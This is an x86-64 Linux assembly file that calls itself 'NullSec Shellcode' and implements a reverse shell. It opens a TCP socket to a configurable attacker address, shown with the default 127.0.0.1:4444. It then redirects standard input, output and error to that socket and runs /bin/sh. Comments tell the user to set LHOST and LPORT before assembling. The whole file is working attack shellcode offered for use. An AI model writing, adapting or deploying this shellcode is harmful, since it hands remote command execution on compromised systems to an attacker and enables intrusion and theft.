; NullSec Shellcode - Linux x64 Reverse Shell
; Connects back to attacker and spawns /bin/sh
; Configure LHOST and LPORT before assembly

global _start

section .text

_start:
    ; socket(AF_INET, SOCK_STREAM, 0)
    xor rax, rax
    xor rdi, rdi
    xor rsi, rsi
    push 41                 ; syscall: socket
    pop rax
    push 2                  ; AF_INET
    pop rdi
    push 1                  ; SOCK_STREAM
    pop rsi
    xor rdx, rdx            ; protocol = 0
    syscall
    
    mov rdi, rax            ; save socket fd
    
    ; struct sockaddr_in
    xor rax, rax
    push rax                ; padding
    
    ; CONFIGURE: IP address in hex (default: 127.0.0.1 = 0x0100007f)
    mov dword [rsp-4], 0x0100007f
    
    ; CONFIGURE: Port in network byte order (default: 4444 = 0x5c11)
    mov word [rsp-6], 0x5c11
    
    ; AF_INET = 2
    mov word [rsp-8], 0x2
    sub rsp, 8
    
    ; connect(sockfd, addr, addrlen)
    push 42                 ; syscall: connect
    pop rax
    mov rsi, rsp            ; pointer to sockaddr
    push 16
    pop rdx                 ; addrlen
    syscall
    
    ; dup2(sockfd, 0/1/2)
    xor rsi, rsi
dup_loop:
    push 33                 ; syscall: dup2
    pop rax
    syscall
    inc rsi
    cmp rsi, 3
    jne dup_loop
    
    ; execve("/bin/sh", NULL, NULL)
    xor rax, rax
    push rax
    mov rbx, 0x68732f2f6e69622f
    push rbx
    mov rdi, rsp
    push rax
    mov rsi, rsp
    xor rdx, rdx
    push 59
    pop rax
    syscall
